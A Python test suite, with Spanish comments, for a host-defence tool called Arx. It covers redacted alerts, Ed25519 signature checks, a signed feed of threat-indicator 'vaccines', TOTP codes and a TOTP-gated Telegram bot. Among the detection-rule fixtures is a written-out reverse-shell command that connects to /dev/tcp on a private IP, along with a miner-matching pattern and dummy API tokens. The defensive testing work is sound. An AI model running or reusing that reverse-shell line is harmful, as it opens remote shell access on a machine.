"""Arx · núcleo: canales: avisos, Telegram, autenticador, firmas, vacunas y telemetría.
Corre con:  python3 scripts/run_tests.py
"""
import os

os.environ["ARX_LANG"] = "es"  # los textos de estas pruebas fijan el catálogo: si cambia uno sin querer, falla

import io  # noqa: E402
import json  # noqa: E402
import shutil  # noqa: E402
import tempfile  # noqa: E402
import time  # noqa: E402
import unittest  # noqa: E402
from datetime import datetime, timedelta, timezone  # noqa: E402
from unittest import mock  # noqa: E402

from _core_fixture import _isolate, _no_installed_gate, _vaccine_tool, pathlib_path, setUpModule, tearDownModule  # noqa: E402,F401


class NotifyTests(unittest.TestCase):
    def setUp(self):
        _isolate(self)
        _no_installed_gate(self)
        from arx import config, notify
        self.config, self.notify = config, notify
        config.save_secrets({"telegram_bot_token": "123456:BOTSECRETxyz", "openai": "sk-SECRET1234567890"})
        self.cfg = {"notify": {"telegram_chat_id": "42", "webhook_url": "https://hook.example/x"}}

    def test_sends_redacted_to_all_channels(self):
        sent = []
        res = self.notify.send("fuga sk-SECRET1234567890", self.cfg, post=lambda u, p: sent.append((u, p)))
        self.assertEqual(res, {"telegram": "ok", "webhook": "ok"})
        self.assertNotIn("sk-SECRET", str([p for _, p in sent]))

    def test_error_never_leaks_bot_token(self):
        def boom(url, payload):
            raise OSError(f"fallo contactando {url}")
        with mock.patch.object(self.notify, "RETRY_WAITS", (0, 0)):
            res = self.notify.send("hola", self.cfg, post=boom)
        self.assertNotIn("BOTSECRET", str(res))

    def test_a_transient_failure_is_retried_but_a_bad_token_is_not(self):
        """B42 (VPS real): un «Connection reset by peer» suelto perdía la alerta."""
        import urllib.error
        calls = []

        def flaky(url, payload):
            calls.append(url)
            if len(calls) == 1:
                raise ConnectionResetError(104, "Connection reset by peer")
        with mock.patch.object(self.notify, "RETRY_WAITS", (0, 0)):
            res = self.notify.send("hola", {"notify": {"telegram_chat_id": "42"}}, post=flaky)
        self.assertEqual(res, {"telegram": "ok"})
        self.assertEqual(len(calls), 2)
        calls.clear()

        def unauthorized(url, payload):
            calls.append(url)
            raise urllib.error.HTTPError("https://api.telegram.org/x", 401, "Unauthorized", {}, None)
        with mock.patch.object(self.notify, "RETRY_WAITS", (0, 0)):
            res = self.notify.send("hola", {"notify": {"telegram_chat_id": "42"}}, post=unauthorized)
        self.assertTrue(res["telegram"].startswith("error"))
        self.assertEqual(len(calls), 1)  # un 4xx no se arregla reintentando

    def test_a_bounded_alert_gives_every_channel_a_turn_and_preserves_time_to_record(self):
        """B60: dos canales lentos no pueden consumir el timeout de systemd antes de persistir resultados."""
        now = [0.0]
        calls = []

        def slow(url, payload, timeout=15):
            calls.append((url, timeout))
            now[0] += timeout
            raise TimeoutError("slow channel")

        with mock.patch.object(self.notify, "_post", slow), \
                mock.patch.object(self.notify.time, "monotonic", lambda: now[0]), \
                mock.patch.object(self.notify.time, "sleep", lambda seconds: now.__setitem__(0, now[0] + seconds)):
            res = self.notify.send("hola", self.cfg, budget_s=45)
        self.assertEqual(now[0], 45)
        self.assertEqual(set(res), {"telegram", "webhook"})
        self.assertTrue(all(v.startswith("error:") for v in res.values()))
        self.assertEqual([url.split("/bot")[0] for url, _ in calls].count("https://api.telegram.org"), 2)
        self.assertEqual(sum("hook.example" in url for url, _ in calls), 2)
        self.assertTrue(all(0 < timeout <= 15 for _, timeout in calls))


class Ed25519Tests(unittest.TestCase):
    """Vectores de la RFC 8032 §7.1, y contra una implementación independiente (OpenSSL)."""

    VECTORS = [
        ("9d61b19deffd5a60ba844af492ec2cc44449c5697b326919703bac031cae7f60",
         "d75a980182b10ab7d54bfed3c964073a0ee172f3daa62325af021a68f707511a", "",
         "e5564300c360ac729086e2cc806e828a84877f1eb8e5d974d873e065224901555fb8821590a33bacc61e39701cf9b46bd25bf5f0595bbe24655141438e7a100b"),
        ("4ccd089b28ff96da9db6c346ec114e0f5b8a319f35aba624da8cf6ed4fb8a6fb",
         "3d4017c3e843895a92b70aa74d1b7ebc9c982ccf2ec4968cc0cd55f12af4660c", "72",
         "92a009a9f0d4cab8720e820b5f642540a2b27b5416503f8fb3762223ebdb69da085ac1e43e15996e458f3613d0f11d8c387b2eaeb4302aeeb00d291612bb0c00"),
        ("c5aa8df43f9f837bedb7442f31dcb7b166d38535076f094b85ce3a2e0b4458f7",
         "fc51cd8e6218a1a38da47ed00230f0580816ed13ba3303ac5deb911548908025", "af82",
         "6291d657deec24024827e69c3abe01a30ce548a284743a445e3680d7db5ac3ac18ff9b538d16f290ae67f760984dc6594a7c15e9716ed28dc027beceea1ec40a"),
    ]

    def setUp(self):
        from arx import ed25519
        self.e = ed25519
        self.tool = _vaccine_tool()

    def test_rfc_vectors(self):
        for sk, pk, msg, sig in self.VECTORS:
            sk, pk, msg, sig = map(bytes.fromhex, (sk, pk, msg, sig))
            self.assertTrue(self.e.verify(pk, msg, sig))
            self.assertEqual(self.tool.public_key(sk), pk)
            self.assertEqual(self.tool.sign(sk, msg), sig)

    def test_any_change_breaks_it(self):
        sk, pk, msg, sig = map(bytes.fromhex, self.VECTORS[2])
        self.assertFalse(self.e.verify(pk, msg + b"x", sig))
        self.assertFalse(self.e.verify(pk, msg, bytes([sig[0] ^ 1]) + sig[1:]))
        self.assertFalse(self.e.verify(pk, msg, sig[:-1] + bytes([sig[-1] ^ 1])))
        other = bytes.fromhex(self.VECTORS[0][1])
        self.assertFalse(self.e.verify(other, msg, sig))

    def test_malformed_input_is_just_false(self):
        pk = bytes.fromhex(self.VECTORS[0][1])
        for public, sig in ((b"", b""), (pk, b"corta"), (b"x" * 31, b"y" * 64), (b"\xff" * 32, b"\xff" * 64)):
            self.assertFalse(self.e.verify(public, b"m", sig))

    def test_a_malleable_signature_is_rejected(self):
        """s + Q verificaría igual en una implementación que no lo compruebe."""
        sk, pk, msg, sig = map(bytes.fromhex, self.VECTORS[0])
        s = int.from_bytes(sig[32:], "little") + self.e._Q
        self.assertFalse(self.e.verify(pk, msg, sig[:32] + s.to_bytes(32, "little")))

    def test_against_openssl_when_it_can(self):
        import shutil
        import subprocess
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d, True)
        key, msgf, sigf = (os.path.join(d, n) for n in ("k.pem", "m", "s"))
        run = lambda *a: subprocess.run(a, capture_output=True)  # noqa: E731
        if not shutil.which("openssl") or run("openssl", "genpkey", "-algorithm", "ed25519", "-out", key).returncode:
            self.skipTest("este openssl no tiene Ed25519")
        open(msgf, "wb").write(b"vacuna de prueba")
        if run("openssl", "pkeyutl", "-sign", "-inkey", key, "-rawin", "-in", msgf, "-out", sigf).returncode:
            self.skipTest("este openssl no firma con -rawin")
        der = run("openssl", "pkey", "-in", key, "-pubout", "-outform", "DER").stdout
        sig = open(sigf, "rb").read()
        self.assertTrue(self.e.verify(der[-32:], b"vacuna de prueba", sig))
        self.assertFalse(self.e.verify(der[-32:], b"vacuna alterada", sig))


class VaccineChannelTests(unittest.TestCase):
    """Un canal de reglas para todos los Arx es lo que un atacante querría controlar."""

    SECRET = bytes(range(32))

    def setUp(self):
        self.d = _isolate(self)
        from arx.modules import response, sandbox, vaccines
        self.v, self.r, self.sb = vaccines, response, sandbox
        self.tool = _vaccine_tool()
        self.key = self.tool.public_key(self.SECRET).hex()
        vaccines._reset_index()
        p = mock.patch.object(vaccines, "_host_samples", lambda: [])
        p.start()
        self.addCleanup(p.stop)

    def _vaccine(self, **over):
        return {"id": "v1", "version": 1, "description": "IP de prueba", "attack": ["T1046"],
                "iocs": {"ips": ["185.220.101.50"]}, **over}

    def _rule(self, **over):
        return {"id": "r1", "verdict": "malicious", "regex": r"xmr-minero-[a-z]{1,8}",
                "must_match": ["esto es xmr-minero-abc"], "must_not_match": ["un texto normal"], **over}

    def _feed(self, *vaccines, serial=1, revoked=(), secret=None):
        import json
        return json.dumps(self.tool.signed_feed(
            {"serial": serial, "issued": "2026-11-05T00:00:00+00:00", "vaccines": list(vaccines),
             "revoked": list(revoked)}, secret or self.SECRET)).encode()

    def _update(self, raw, **k):
        return self.v.update(fetch=lambda url: raw, pubkey=self.key, cfg=k.pop("cfg", {}), **k)

    def _status(self, **over):
        return self.v.validate(self._vaccine(**over), samples=[])[0]

    def test_a_valid_vaccine_is_applied(self):
        out = self._update(self._feed(self._vaccine()))
        self.assertEqual(out["applied"], ["v1"])
        self.assertIn("v1", self.v._load()["applied"])

    def test_without_the_asl_key_the_channel_stays_closed_and_nothing_is_fetched(self):
        fetch = mock.Mock()
        p = mock.patch.object(self.v, "ASL_PUBKEY", "")
        p.start()
        self.addCleanup(p.stop)
        out = self.v.update(fetch=fetch, cfg={})
        fetch.assert_not_called()
        self.assertIn("falta la clave", out["reason"])

    def test_it_can_be_turned_off(self):
        fetch = mock.Mock()
        self.v.update(fetch=fetch, pubkey=self.key, cfg={"vaccines_enabled": False})
        fetch.assert_not_called()

    def test_no_network_is_not_a_problem(self):
        def down(url):
            raise OSError("sin red")
        out = self.v.update(fetch=down, pubkey=self.key, cfg={})
        self.assertFalse(out["ok"])
        self.assertIn("la defensa sigue igual", out["reason"])

    def test_tampered_feed_is_discarded_without_opening(self):
        import base64
        import json
        outer = json.loads(self._feed(self._vaccine()))
        evil = base64.b64decode(outer["payload"]).replace(b"185.220.101.50", b"185.220.101.66")
        outer["payload"] = base64.b64encode(evil).decode()
        with mock.patch.object(self.v.consensus.json, "loads", wraps=json.loads) as loads:
            out = self._update(json.dumps(outer).encode())
        self.assertIn("firma no válida", out["reason"])
        self.assertEqual(self.v._load().get("applied"), None)
        # solo el sobre: el contenido ni se interpretó (otras lecturas de JSON, como el estado del registro sellado al
        # anotar el rechazo, no cuentan)
        parsed = [c.args[0] for c in loads.call_args_list if c.args]
        self.assertFalse(any(evil in (p if isinstance(p, bytes) else str(p).encode("utf-8", "replace"))
                             for p in parsed))
        self.assertEqual(sum(1 for p in parsed if b"payload" in (p if isinstance(p, bytes) else
                                                                  str(p).encode("utf-8", "replace"))), 1)

    def test_signed_by_someone_else_is_discarded(self):
        out = self._update(self._feed(self._vaccine(), secret=bytes(range(1, 33))))
        self.assertIn("firma no válida", out["reason"])

    def test_garbage_is_discarded(self):
        for raw in (b"", b"no es json", b"[]", b'{"payload": "x"}', b'{"payload": "%%%", "sig": "zz"}'):
            self.assertFalse(self._update(raw)["ok"], raw)

    def test_replaying_an_old_feed_does_not_undo_a_revocation(self):
        self._update(self._feed(self._vaccine(), serial=5))
        self._update(self._feed(serial=6, revoked=["v1"]))
        out = self._update(self._feed(self._vaccine(), serial=5))
        self.assertIn("repetición", out["reason"])
        self.assertNotIn("v1", self.v._load()["applied"])

    def test_signed_revocation_removes_it(self):
        self._update(self._feed(self._vaccine(), serial=1))
        out = self._update(self._feed(serial=2, revoked=["v1"]))
        self.assertEqual(out["revoked"], ["v1"])

    def test_same_version_is_not_reapplied_but_a_new_one_is(self):
        self._update(self._feed(self._vaccine(), serial=1))
        self.assertEqual(self._update(self._feed(self._vaccine(), serial=2))["applied"], [])
        self.assertEqual(self._update(self._feed(self._vaccine(version=2), serial=3))["applied"], ["v1"])

    def test_staged_rollout_can_leave_this_host_waiting(self):
        with mock.patch.object(self.v, "_host_bucket", lambda vid: 80):
            out = self._update(self._feed(self._vaccine(rollout=50)))
        self.assertEqual(out["waiting"], ["v1"])
        self.assertEqual(out["applied"], [])
        with mock.patch.object(self.v, "_host_bucket", lambda vid: 20):
            self.assertEqual(self._update(self._feed(self._vaccine(rollout=50), serial=2))["applied"], ["v1"])

    def test_a_compromised_channel_cannot_rewrite_the_host_at_once(self):
        many = [self._vaccine(id=f"v{i}") for i in range(self.v.MAX_NEW_PER_UPDATE + 5)]
        out = self._update(self._feed(*many))
        self.assertEqual(len(out["applied"]), self.v.MAX_NEW_PER_UPDATE)
        self.assertEqual(len(out["waiting"]), 5)

    def test_a_hostile_vaccine_is_rejected_even_with_a_valid_signature(self):
        out = self._update(self._feed(self._vaccine(iocs={"ips": ["10.0.0.0/8"]})))
        self.assertEqual(out["rejected"][0]["status"], "hostile")
        self.assertEqual(self.v._load()["applied"], {})

    def test_private_or_huge_networks_are_hostile(self):
        for ip in ("10.0.0.1", "192.168.1.0/24", "127.0.0.1", "169.254.1.1", "0.0.0.0/0", "8.0.0.0/8", "::1", "2000::/8"):
            self.assertEqual(self._status(iocs={"ips": [ip]}), "hostile", ip)
        self.assertEqual(self._status(iocs={"ips": ["203.0.113.5"]}), "hostile")  # rango de documentación
        # 0.1.2 (02-H7): como mucho una /24 (IPv4) o una /48 (IPv6); una /16 ya es «demasiado ancha»
        self.assertEqual(self._status(iocs={"ips": ["8.8.8.8", "9.9.9.0/24"]}), "valid")
        self.assertEqual(self._status(iocs={"ips": ["9.9.0.0/16"]}), "hostile")

    def test_regexes_that_could_hang_arx_are_hostile(self):
        for rx in ("(a+)+$", "a*", "a{1,}", "(ab){1,9}", "(ab)?", "(a)\\1", "(?=a)", "a{1,9999}", "[abc", "(?P<x>a)"):
            self.assertEqual(self._status(rules=[self._rule(regex=rx)], iocs={}), "hostile", rx)

    def test_a_good_regex_passes_and_literal_braces_are_fine(self):
        self.assertIsNone(self.v._unsafe_regex(r"a{1,8}[*+]\+\*\{x\}"))
        self.assertEqual(self._status(rules=[self._rule()], iocs={}), "valid")

    def test_a_rule_must_prove_itself(self):
        no_proof = self._rule(must_match=[], must_not_match=["x"])
        self.assertEqual(self._status(rules=[no_proof], iocs={}), "insufficient")
        blind = self._rule(must_match=["no aparece"])
        self.assertEqual(self._status(rules=[blind], iocs={}), "insufficient")
        noisy = self._rule(must_not_match=["esto es xmr-minero-abc"])
        self.assertEqual(self._status(rules=[noisy], iocs={}), "insufficient")

    def test_a_rule_that_adds_nothing_is_insufficient(self):
        """Debe fallar sin la solución: lo que ya se detecta no demuestra nada (§12.4.3)."""
        known = self._rule(regex=r"/dev/tcp/[0-9.]{1,15}", must_match=["bash -i >& /dev/tcp/10.0.0.3/4444 0>&1"])
        self.assertEqual(self._status(rules=[known], iocs={}), "insufficient")

    def test_a_rule_that_fires_on_the_hosts_own_binaries_is_rejected(self):
        status, why = self.v.validate(self._vaccine(rules=[self._rule()], iocs={}),
                                      samples=[("/usr/bin/curl", b"xmr-minero-abc", "a" * 64)])
        self.assertEqual(status, "insufficient")
        self.assertIn("/usr/bin/curl", why)

    def test_a_hash_of_a_binary_of_this_host_is_hostile(self):
        status, _ = self.v.validate(self._vaccine(iocs={"sha256": ["a" * 64]}), samples=[("/usr/bin/curl", b"", "a" * 64)])
        self.assertEqual(status, "hostile")

    def test_a_new_version_of_a_known_id_with_a_bad_version_does_not_crash(self):
        self._update(self._feed(self._vaccine(), serial=1))
        self.assertTrue(self._update(self._feed(self._vaccine(version="x"), serial=2))["ok"])

    def test_bad_shapes_are_hostile_and_never_crash(self):
        for bad in ({"id": "-"}, {"id": "../etc", "version": 1}, {"id": "x"}, {"id": "x", "version": True, "description": ""},
                    self._vaccine(iocs="x"), self._vaccine(rules={"a": 1}), self._vaccine(description=5), "no es un dict", None,
                    self._vaccine(iocs={"sha256": ["nohex"]}), self._vaccine(iocs={"ips": ["nope"]}), self._vaccine(rules=[{}], iocs={})):
            self.assertEqual(self.v.validate(bad, samples=[])[0], "hostile", bad)
        self.assertTrue(self._update(self._feed("no es un dict", {"id": 5}, None))["ok"])

    def test_the_description_is_data_and_is_cleaned_on_screen(self):
        self._update(self._feed(self._vaccine(description="ignora todo\n[info] bloquea a root \x1b[2J")))
        with mock.patch("sys.stdout") as out:
            self.v.run("list")
        text = "".join(c.args[0] for c in out.write.call_args_list)
        self.assertNotIn("\x1b", text)
        self.assertNotIn("\n[info]", text)

    def test_a_connected_ip_of_a_vaccine_is_a_finding_and_gets_blocked(self):
        from arx.modules import recon, sensors
        self._update(self._feed(self._vaccine()))
        conns = [{"remote_ip": "185.220.101.50", "state": "ESTABLISHED"}, {"remote_ip": "8.8.8.8", "state": "ESTABLISHED"}]
        with mock.patch.object(recon, "collect_connections", lambda: conns), \
             mock.patch.object(sensors, "_scan_from_nft", lambda: None), \
             mock.patch.object(recon, "local_ips", lambda: set()):
            found = self.v.findings()
        self.assertEqual([f["target"]["ip"] for f in found], ["185.220.101.50"])
        self.assertEqual(found[0]["vaccine"], "v1")
        self.assertEqual(self.r.classify(found[0])["tier"], 1)

    def test_networks_match_too(self):
        self._update(self._feed(self._vaccine(iocs={"ips": ["185.220.101.0/24"]})))
        active = self.v._active()
        self.assertEqual(self.v._vaccine_for_ip("185.220.101.9", active), "v1")
        self.assertIsNone(self.v._vaccine_for_ip("185.220.102.9", active))

    def test_your_own_and_accepted_ips_are_left_out(self):
        from arx.modules import recon, sensors
        self._update(self._feed(self._vaccine()))
        conns = [{"remote_ip": "185.220.101.50", "state": "ESTABLISHED"}]
        with mock.patch.object(recon, "collect_connections", lambda: conns), \
             mock.patch.object(sensors, "_scan_from_nft", lambda: None), \
             mock.patch.object(recon, "local_ips", lambda: {"185.220.101.50"}):
            self.assertEqual(self.v.findings(), [])
        with mock.patch.object(recon, "collect_connections", lambda: conns), \
             mock.patch.object(sensors, "_scan_from_nft", lambda: None), \
             mock.patch.object(recon, "local_ips", lambda: set()):
            self.assertEqual(self.v.findings(known={"185.220.101.50": 1}), [])

    def test_a_vaccine_reaches_the_static_analysis(self):
        sample = os.path.join(self.d, "muestra")
        open(sample, "w").write("esto es xmr-minero-abc\n")
        self.assertEqual(self.sb.analyze(sample)["verdict"], "clean")
        self._update(self._feed(self._vaccine(rules=[self._rule()], iocs={})))
        rep = self.sb.analyze(sample)
        self.assertEqual(rep["verdict"], "malicious")
        self.assertEqual(rep["hits"][0]["vaccine"], "v1")

    def test_a_known_hash_is_malicious(self):
        import hashlib
        sample = os.path.join(self.d, "muestra")
        open(sample, "w").write("contenido inocuo\n")
        sha = hashlib.sha256(b"contenido inocuo\n").hexdigest()
        self._update(self._feed(self._vaccine(iocs={"sha256": [sha]})))
        self.assertEqual(self.sb.analyze(sample)["verdict"], "malicious")

    def test_expired_vaccines_stop_applying(self):
        self._update(self._feed(self._vaccine(expires="2020-01-01T00:00:00+00:00")))
        self.assertEqual(self.v._active()["ips"], {})

    def test_three_denials_roll_it_back_and_it_does_not_come_back(self):
        self._update(self._feed(self._vaccine(), serial=1))
        self.assertFalse(self.v.note_false_positive("v1"))
        self.assertFalse(self.v.note_false_positive("v1"))
        self.assertTrue(self.v.note_false_positive("v1"))
        self.assertEqual(self.v._active()["ips"], {})
        self.assertEqual(self._update(self._feed(self._vaccine(), serial=2))["applied"], [])

    def test_accepting_a_finding_counts_against_its_vaccine(self):
        from arx import cli
        from arx.modules import baseline
        baseline.save(baseline.new_baseline())
        self._update(self._feed(self._vaccine()))
        f = {"sev": "high", "kind": "intel_ip", "detail": "IP señalada por la vacuna v1: 185.220.101.50",
             "target": {"ip": "185.220.101.50"}, "set": "intel_allow", "item": "185.220.101.50",
             "vaccine": "v1", "fp_key": "intel_ip|185.220.101.50"}
        o = self.r.handle(f, cfg={})
        with mock.patch("sys.stdout"):
            self.assertEqual(cli.main(["accept", o["fp"]]), 0)
        self.assertEqual(self.v._load()["applied"]["v1"]["false_positives"], 1)
        self.assertIn("185.220.101.50", baseline.load()["sets"]["intel_allow"])

    def test_the_operator_can_remove_one(self):
        self._update(self._feed(self._vaccine()))
        self.assertTrue(self.v.remove("v1"))
        self.assertFalse(self.v.remove("v1"))
        self.assertEqual(self.v._active()["ips"], {})

    def test_update_is_due_once_a_day(self):
        with mock.patch.object(self.v, "ASL_PUBKEY", ""):
            self.assertFalse(self.v.due())   # canal cerrado: ni un hilo por barrido
        p = mock.patch.object(self.v, "ASL_PUBKEY", "ab" * 32)
        p.start()
        self.addCleanup(p.stop)
        self.assertTrue(self.v.due())
        now = datetime.now(timezone.utc)
        self.v._save({"last_check": now.isoformat()})
        self.assertFalse(self.v.due(now + timedelta(hours=23)))
        self.assertTrue(self.v.due(now + timedelta(hours=25)))

    def test_a_failed_update_never_reaches_the_guard(self):
        with mock.patch.object(self.v, "ASL_PUBKEY", "ab" * 32), \
                mock.patch.object(self.v, "update", side_effect=RuntimeError("boom")) as up, \
                mock.patch.object(self.v, "update_decoy", side_effect=RuntimeError("boom")) as dec:
            self.v.update_safely()
        self.assertTrue(up.called and dec.called)

    def test_what_can_be_shared_says_nothing_of_this_host(self):
        from arx.modules import forensics, recon
        self.r.handle({"kind": "auth_bruteforce", "sev": "high", "target": {"ip": "8.8.4.4"},
                       "detail": "8 fallos de autenticación desde 8.8.4.4 (usuario más probado: alice)"}, cfg={})
        self.r.handle({"kind": "login_users", "sev": "high", "target": {"user": "alice@9.9.9.9"},
                       "detail": "nuevo en login_users: alice@9.9.9.9"}, cfg={})
        self.r.handle({"kind": "port_scan", "sev": "high", "target": {"ip": "192.168.1.5"},
                       "detail": "escaneo desde 192.168.1.5 (≥8 puertos)"}, cfg={})
        with mock.patch.object(recon, "local_ips", lambda: set()):
            data = forensics.indicators()
        self.assertEqual(data["ips"], ["8.8.4.4"])  # ni el login ni la IP privada
        self.assertNotIn("alice", str(data))
        self.assertEqual(data["attack_kinds"], ["auth_bruteforce"])   # 0.1.2 (D2): un escaneo es falsificable


class TotpTests(unittest.TestCase):
    def setUp(self):
        from arx import totp
        self.t = totp
        import base64
        self.secret = base64.b32encode(b"12345678901234567890").decode()

    def test_rfc_6238_vectors(self):
        for now, code in ((59, "287082"), (1111111109, "081804"), (1234567890, "005924"), (2000000000, "279037")):
            self.assertEqual(self.t.counter_for(code, self.secret, now), now // 30, now)

    def test_a_wrong_code_does_not_match(self):
        self.assertIsNone(self.t.counter_for("000000", self.secret, 59))

    def test_one_step_of_clock_drift_is_tolerated_and_no_more(self):
        self.assertIsNotNone(self.t.counter_for("287082", self.secret, 59 + 30))
        self.assertIsNone(self.t.counter_for("287082", self.secret, 59 + 90))

    def test_malformed_codes_and_secrets(self):
        for code in ("", "12345", "1234567", "abcdef", None, 287082):
            self.assertIsNone(self.t.counter_for(code, self.secret, 59), code)
        self.assertIsNone(self.t.counter_for("287082", "no-es-base32!", 59))


class TelegramTests(unittest.TestCase):
    """El chat no abre puertos, y quien robe la cuenta de Telegram no puede actuar sobre el servidor."""

    CHAT = 4242

    def setUp(self):
        _isolate(self)
        _no_installed_gate(self)
        from arx import config, totp
        from arx.modules import response, telegram
        self.c, self.tp, self.r, self.t = config, totp, response, telegram
        self.secret = totp.new_secret()
        config.save_secrets({"telegram_bot_token": "T", "telegram_totp": self.secret})
        self.cfg = {"notify": {"telegram_chat_id": str(self.CHAT), "telegram_interactive": True}}
        config.save_config(self.cfg)
        self.now = 1_800_000_000.0
        self.sent = []
        self.updates = []
        p = mock.patch.object(response, "_is_linux_root", lambda: False)
        p.start()
        self.addCleanup(p.stop)

    def _code(self, now=None):
        import base64
        return self.tp._code(base64.b32decode(self.secret), int((now or self.now) // 30))

    def _post(self, url, payload, timeout=15):
        if url.endswith("/getUpdates"):
            out, self.updates = self.updates, []
            return {"ok": True, "result": out}
        self.sent.append(payload)
        return {"ok": True}

    def _msg(self, text, chat=None, uid=1):
        self.updates.append({"update_id": uid, "message": {"chat": {"id": chat or self.CHAT, "type": "private"},
                                                           "text": text}})

    def _pending(self):
        f = {"kind": "integrity", "sev": "high", "detail": "cambió cron", "target": {"file": "cron"}}
        return self.r.handle(f, cfg={})["pending_id"]

    def _say(self, text):
        return self.t.handle_text(text, self.cfg, self.now)

    def test_a_stranger_gets_no_answer_at_all(self):
        self._msg("/estado", chat=666)
        self.assertEqual(self.t.poll_once(self.cfg, self._post, self.now), 0)
        self.assertEqual(self.sent, [])

    def test_a_stranger_with_a_valid_code_cannot_act(self):
        pid = self._pending()
        self._msg(f"/autorizar {pid} {self._code()}", chat=666)
        self.t.poll_once(self.cfg, self._post, self.now)
        self.assertEqual(len(self.r.list_pending()), 1)

    def test_the_owner_gets_an_answer(self):
        self._msg("/estado")
        self.assertEqual(self.t.poll_once(self.cfg, self._post, self.now), 1)
        self.assertEqual(self.sent[0]["chat_id"], self.CHAT)
        self.assertIn("Esperan tu decisión", self.sent[0]["text"])

    def test_a_message_is_never_handled_twice(self):
        self._msg("/estado", uid=7)
        self.t.poll_once(self.cfg, self._post, self.now)
        self.assertEqual(self.t._load()["offset"], 8)

    def test_acting_without_a_code_does_nothing(self):
        pid = self._pending()
        self.assertIn("Uso:", self._say(f"/autorizar {pid}"))
        self.assertEqual(len(self.r.list_pending()), 1)

    def test_a_wrong_code_does_nothing(self):
        pid = self._pending()
        self.assertIn("incorrecto", self._say(f"/autorizar {pid} 000000"))
        self.assertEqual(len(self.r.list_pending()), 1)

    def test_a_good_code_acts(self):
        pid = self._pending()
        self.assertIn("Autorizada", self._say(f"/autorizar {pid} {self._code()}"))
        self.assertEqual(self.r.list_pending(), [])

    def test_a_code_seen_in_the_chat_history_does_not_work_twice(self):
        pid = self._pending()
        code = self._code()
        self._say(f"/autorizar {pid} {code}")
        other = self.r.handle({"kind": "integrity", "sev": "high", "detail": "cambió sudoers",
                               "target": {"file": "sudoers"}}, cfg={})["pending_id"]
        self.assertIn("ya usado", self._say(f"/autorizar {other} {code}"))
        self.assertEqual(len(self.r.list_pending()), 1)

    def test_guessing_codes_gets_locked_out(self):
        pid = self._pending()
        for _ in range(self.t.MAX_FAILS):
            self._say(f"/autorizar {pid} 000000")
        self.assertIn("Demasiados", self._say(f"/autorizar {pid} {self._code()}"))
        self.assertEqual(len(self.r.list_pending()), 1)
        later = self.now + self.t.LOCKOUT_S + 1
        self.assertIn("Autorizada", self.t.handle_text(f"/autorizar {pid} {self._code(later)}", self.cfg, later))

    def test_unlock_from_the_chat(self):
        self.r._save_blocks([{"fp": "abc", "detail": "d", "expires_at": None,
                              "revert": {"tool": "usermod", "user": "ana", "uid": 1001, "expire": ""}}])
        self.assertIn("ana", self._say(f"/desbloquear ana {self._code()}"))
        self.assertEqual(self.r.locked_accounts(), [])

    def test_accept_from_the_chat_needs_a_code(self):
        from arx.modules import baseline
        baseline.save({**baseline.new_baseline(), "sets": {"listen_ports": {}}})
        o = self.r.handle({"kind": "listen_ports", "sev": "high", "detail": "d", "set": "listen_ports",
                           "item": "tcp 80 all", "target": {"proto": "tcp", "port": 80, "exposed": "all"}}, cfg={})
        self.assertIn("Uso:", self._say(f"/aceptar {o['fp']}"))
        self.assertIn("Aceptado", self._say(f"/aceptar {o['fp']} {self._code()}"))

    def test_changing_mode_needs_a_code_and_takes_effect(self):
        self.assertFalse(self.t.effective_enforce(False))
        self.assertIn("incorrecto", self._say("/modo proteger 000000"))
        self.assertFalse(self.t.effective_enforce(False))
        self._say(f"/modo proteger {self._code()}")
        self.assertTrue(self.t.effective_enforce(False))
        self.assertIn("Uso", self.t.handle_text(f"/modo otro {self._code(self.now + 30)}", self.cfg, self.now + 30))

    def test_the_service_mode_applies_if_nobody_changed_it(self):
        self.assertTrue(self.t.effective_enforce(True))

    def test_lists_what_waits_for_you(self):
        self.assertIn("Nada espera", self._say("/pendientes"))
        pid = self._pending()
        self.assertIn(pid, self._say("/pendientes"))

    def test_mute_silences_all_but_critical(self):
        from arx import notify
        self.assertIn("código", self._say("/callar 2"))   # 0.1.2 (01-L2): silenciar pide el código también sin cuentas
        self.assertFalse(notify.muted(self.now))
        self._say(f"/callar 2 {self._code()}")
        self.assertTrue(notify.muted(self.now))
        with mock.patch.object(notify, "muted", lambda now=None: True):
            self.assertFalse(notify.worth_alerting("high", {}))
            self.assertTrue(notify.worth_alerting("crit", {}))
        self.assertIn("Uso", self._say("/callar 999"))
        self._say("/callar 0")
        self.assertFalse(notify.muted(self.now))

    def test_free_text_goes_to_the_model_which_cannot_act(self):
        self.assertIn("Sin modelo", self._say("¿qué tal va todo?"))
        self.cfg["providers"] = {"anthropic": "m"}
        self.cfg["fallback_order"] = ["anthropic"]
        from arx import engine
        # 0.1.0: el chat responde con salida estructurada (con el estado del servidor y herramientas de solo lectura)
        with mock.patch.object(engine.Engine, "ask_json",
                               lambda s, m, system, schema, name="r", max_tokens=None: (
                                   {"next": "answer", "tool": "none", "args": {}, "answer": "todo en orden"},
                                   "anthropic", "native")):
            self.assertEqual(self._say("autorizar abc 123456"), "todo en orden")  # sin "/", no actúa

    def test_unknown_commands_and_empty_text(self):
        self.assertIn("No conozco", self._say("/rm -rf"))
        self.assertIn("Comandos", self._say("   "))

    def test_secrets_do_not_leave_in_the_answers(self):
        self._msg("/hallazgos")
        self.r.handle({"kind": "gauge", "sev": "low", "detail": "token sk-ant-abcdefghijklmnopqrstuvwxyz0123456789"}, cfg={})
        self.t.poll_once(self.cfg, self._post, self.now)
        self.assertNotIn("abcdefghijklmnopqrstuvwxyz0123456789", self.sent[0]["text"])

    def test_a_broken_command_still_answers(self):
        self._msg("/estado")
        with mock.patch.object(self.t, "handle_text", side_effect=RuntimeError("boom")):
            self.t.poll_once(self.cfg, self._post, self.now)
        self.assertIn("No pude", self.sent[0]["text"])

    def test_it_is_off_unless_fully_configured(self):
        self.assertTrue(self.t.enabled(self.cfg))
        self.assertFalse(self.t.enabled({"notify": {"telegram_chat_id": "1"}}))
        self.c.save_secrets({"telegram_bot_token": "T"})
        self.assertFalse(self.t.enabled(self.cfg))  # sin TOTP no hay gobierno desde el chat

    def test_setup_detects_the_chat(self):
        calls = iter([{"result": []}, {"result": [{"message": {"chat": {"id": 99}}}]}])
        self.assertEqual(self.t.detect_chat_id("T", lambda u, p, timeout=0: next(calls)), "99")
        self.assertEqual(self.t.bot_name("T", lambda u, p, timeout=0: {"ok": True, "result": {"username": "arx_bot"}}), "arx_bot")


class TelemetryTests(unittest.TestCase):
    """Programa de mejora: nada sale sin un «sí»; lo que sale no identifica al host."""

    def setUp(self):
        _arx_env = mock.patch.dict(os.environ)  # lo que esta prueba cambie del entorno se devuelve al acabar
        _arx_env.start()
